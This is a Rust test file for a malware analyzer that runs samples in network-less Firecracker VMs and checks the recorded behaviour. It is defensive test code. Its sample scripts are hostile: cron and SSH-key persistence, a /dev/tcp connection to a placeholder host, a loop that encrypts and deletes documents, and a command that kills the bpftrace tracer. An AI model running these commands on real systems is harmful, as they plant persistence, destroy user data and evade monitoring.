//! Dynamic runs in real VMs without a network.
//!
//! The variables are the same as for `kvm_static`. The image directory must
//! also have the dynamic image.

mod common;

use std::fs;
use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{Duration, Instant};

use common::TestServer;
use uuid::Uuid;
use zorva_analyzer::images::{ImageName, verify_image};
use zorva_analyzer::sandbox::{
    BackendOptions, FirecrackerBackend, FirecrackerBinaries, HostPaths, RunSpec,
    SandboxBackend as _, detect_backend,
};
use zorva_analyzer_guest::dynamic::results::{
    DynamicRunResult, PersistenceKind, SampleExit, SampleKind, Tracer,
};
use zorva_analyzer_guest::protocol::{
    AGENT_PORT, DynamicRequest, GuestMessage, HostMessage, read_message, write_message,
};
use zorva_core::deep_scan::NetworkProfile;

const FAKE_JAILER: &str = r#"#!/bin/sh
while [ $# -gt 0 ]; do
  case "$1" in
    --id) id=$2 ;;
    --exec-file) exec=$2 ;;
    --chroot-base-dir) base=$2 ;;
    --) shift; break ;;
  esac
  shift
done
cd "$base/${exec##*/}/$id/root" || exit 1
exec "$exec" --id "$id" "$@"
"#;

fn env(name: &str) -> PathBuf {
    PathBuf::from(std::env::var_os(name).unwrap_or_else(|| panic!("set {name}")))
}

struct Host {
    backend: FirecrackerBackend,
    image: zorva_analyzer::sandbox::PreparedImage,
    dir: PathBuf,
}

impl Host {
    async fn new(server: &TestServer) -> Self {
        let dir = server.state_dir().to_path_buf();
        let uid = fs::metadata(&dir).unwrap().uid();
        let binaries = detect_backend(&server.config.sandbox, &HostPaths::default())
            .await
            .unwrap();
        let mut options = BackendOptions {
            jail_base: dir.join("jail"),
            cgroup_root: PathBuf::from("/sys/fs/cgroup"),
            uid_base: server.config.sandbox.uid_base,
            slots: 1,
        };
        let mut jailer = binaries.jailer.clone();
        if uid != 0 {
            jailer = dir.join("jailer");
            fs::write(&jailer, FAKE_JAILER).unwrap();
            fs::set_permissions(&jailer, fs::Permissions::from_mode(0o755)).unwrap();
            options.cgroup_root = dir.join("cgroup");
            options.uid_base = uid;
        }
        let backend =
            FirecrackerBackend::new(FirecrackerBinaries { jailer, ..binaries }, options).unwrap();
        let key = fs::read(env("ZORVA_TEST_IMAGE_KEY")).unwrap();
        let images = env("ZORVA_TEST_ANALYZER_IMAGE");
        let image = verify_image(&images, ImageName::Dynamic, &key).unwrap();
        let image = backend.prepare(&image).await.unwrap();
        Self {
            backend,
            image,
            dir,
        }
    }

    async fn run(&self, kind: SampleKind, sample: &[u8], seconds: u64) -> DynamicRunResult {
        let result = self.try_run(kind, sample, seconds).await;
        assert_eq!(result.tool_errors, []);
        result
    }

    async fn try_run(&self, kind: SampleKind, sample: &[u8], seconds: u64) -> DynamicRunResult {
        let disk = self.dir.join(format!("sample-{}", Uuid::new_v4()));
        fs::write(&disk, sample).unwrap();
        let size = sample.len() as u64;
        let spec = RunSpec {
            run_id: Uuid::new_v4(),
            image: self.image.clone(),
            sample_disk: disk,
            sample_size: size,
            signatures_disk: None,
            scratch_bytes: 1 << 31,
            vcpus: 2,
            memory_mib: 1024,
            cpu_set: None,
            network_profile: NetworkProfile::None,
            vsock_port: AGENT_PORT,
        };
        let started = Instant::now();
        let mut handle = self.backend.start(spec).await.unwrap();
        let console = handle.run_dir().join("serial.log");
        let request = DynamicRequest {
            job_id: "test".to_owned(),
            sample_size: size,
            sample_device: PathBuf::from("/dev/vdb"),
            kind,
            interpreter: None,
            time_limit_secs: seconds,
            network: None,
        };
        let session = async {
            let stream = handle.connect().await.map_err(|error| error.to_string())?;
            let mut stream = tokio::io::BufReader::new(stream);
            for message in [HostMessage::Hello, HostMessage::RunDynamic { request }] {
                write_message(&mut stream, &message)
                    .await
                    .map_err(|error| error.to_string())?;
            }
            loop {
                match read_message(&mut stream).await {
                    Ok(Some(GuestMessage::Ready { .. } | GuestMessage::Progress { .. })) => {}
                    Ok(Some(GuestMessage::DynamicResult { result })) => return Ok(*result),
                    other => return Err(format!("{other:?}")),
                }
            }
        };
        let limit = Duration::from_secs(seconds + 30);
        let result = tokio::time::timeout(limit, session)
            .await
            .unwrap_or_else(|_| Err("time limit of the host".to_owned()));
        let console = fs::read_to_string(console).unwrap_or_default();
        self.backend.destroy(handle).await;
        let result = result.unwrap_or_else(|error| panic!("{error}\n{console}"));
        println!("after {:?}: {result:#?}", started.elapsed());
        result
    }
}

fn programs(result: &DynamicRunResult) -> String {
    let lines: Vec<String> = result.processes.iter().map(|p| p.argv.join(" ")).collect();
    lines.join("\n")
}

fn paths(result: &DynamicRunResult) -> Vec<&str> {
    result.files.iter().map(|file| file.path.as_str()).collect()
}

#[tokio::test]
#[ignore = "needs /dev/kvm, Firecracker and a built dynamic image"]
async fn dynamic_runs_record_the_behavior_of_scripts() {
    let server = TestServer::start().await;
    let host = Host::new(&server).await;

    let script = b"#!/bin/bash
(crontab -l 2>/dev/null; echo '* * * * * /tmp/x') | crontab -
sudo sh -c 'echo x > /etc/cron.d/job'
mkdir -p ~/.ssh && echo key >> ~/.ssh/authorized_keys
echo payload > /tmp/dropped && touch -d 2001-01-01 /tmp/dropped
exec 3<>/dev/tcp/192.0.2.7/4444
exit 3
";
    let result = host.run(SampleKind::Script, script, 60).await;
    assert_eq!(result.tracer, Tracer::Bpftrace);
    assert_eq!(result.exit, SampleExit::Code(3));
    let kinds: Vec<_> = result.persistence.iter().map(|p| p.kind).collect();
    assert_eq!(
        kinds
            .iter()
            .filter(|k| **k == PersistenceKind::Cron)
            .count(),
        2
    );
    assert!(kinds.contains(&PersistenceKind::SshKey));
    assert!(
        paths(&result).contains(&"/tmp/dropped"),
        "{:?}",
        paths(&result)
    );
    assert!(programs(&result).contains("sudo sh -c echo x > /etc/cron.d/job"));
    assert_eq!(
        result.processes[0].argv,
        ["/bin/bash", "/home/sample/sample"],
        "the start command of the agent is not a program of the sample"
    );
    assert!(result.processes.iter().any(|process| process.uid == 0));
    assert!(
        result
            .connections
            .iter()
            .any(|c| c.address.to_string() == "192.0.2.7" && c.port == 4444)
    );

    let encrypt = b"#!/bin/sh
for f in ~/Documents/*; do openssl enc -aes-256-cbc -k x -in \"$f\" -out \"$f.locked\" && rm \"$f\"; done
";
    let result = host.run(SampleKind::Script, encrypt, 60).await;
    assert_eq!(result.encrypted_documents, 24);

    let result = host
        .run(SampleKind::Script, b"#!/bin/sh\nsleep infinity\n", 25)
        .await;
    assert_eq!(result.exit, SampleExit::TimeLimit);
    assert!(programs(&result).contains("sleep infinity"));

    let kill_tracer = b"#!/bin/sh\nsudo pkill bpftrace\nsleep 1\necho x | sudo tee /tmp/y\n";
    let result = host.try_run(SampleKind::Script, kill_tracer, 60).await;
    assert_eq!(result.tracer, Tracer::None);
    assert_eq!(result.tool_errors[0].tool, "bpftrace");
}

fn compile(dir: &Path) -> Vec<u8> {
    let source = dir.join("clean.c");
    fs::write(&source, include_bytes!("fixtures/clean/clean.c")).unwrap();
    let binary = dir.join("clean-dynamic");
    let status = Command::new("cc")
        .arg("-o")
        .args([&binary, &source])
        .status()
        .unwrap();
    assert!(status.success());
    fs::read(binary).unwrap()
}

#[tokio::test]
#[ignore = "needs /dev/kvm, Firecracker and a built dynamic image"]
async fn dynamic_runs_start_programs() {
    let server = TestServer::start().await;
    let host = Host::new(&server).await;
    let program = compile(server.state_dir());
    let result = host.run(SampleKind::Elf, &program, 60).await;
    assert_eq!(result.exit, SampleExit::Code(0));
    assert_eq!(result.persistence, []);
    assert_eq!(result.encrypted_documents, 0);

    let mut other = program;
    // A program for 64-bit ARM.
    other[18] = 183;
    let result = host.run(SampleKind::Elf, &other, 60).await;
    assert!(
        matches!(result.exit, SampleExit::NotStarted(_)),
        "{:?}",
        result.exit
    );
}
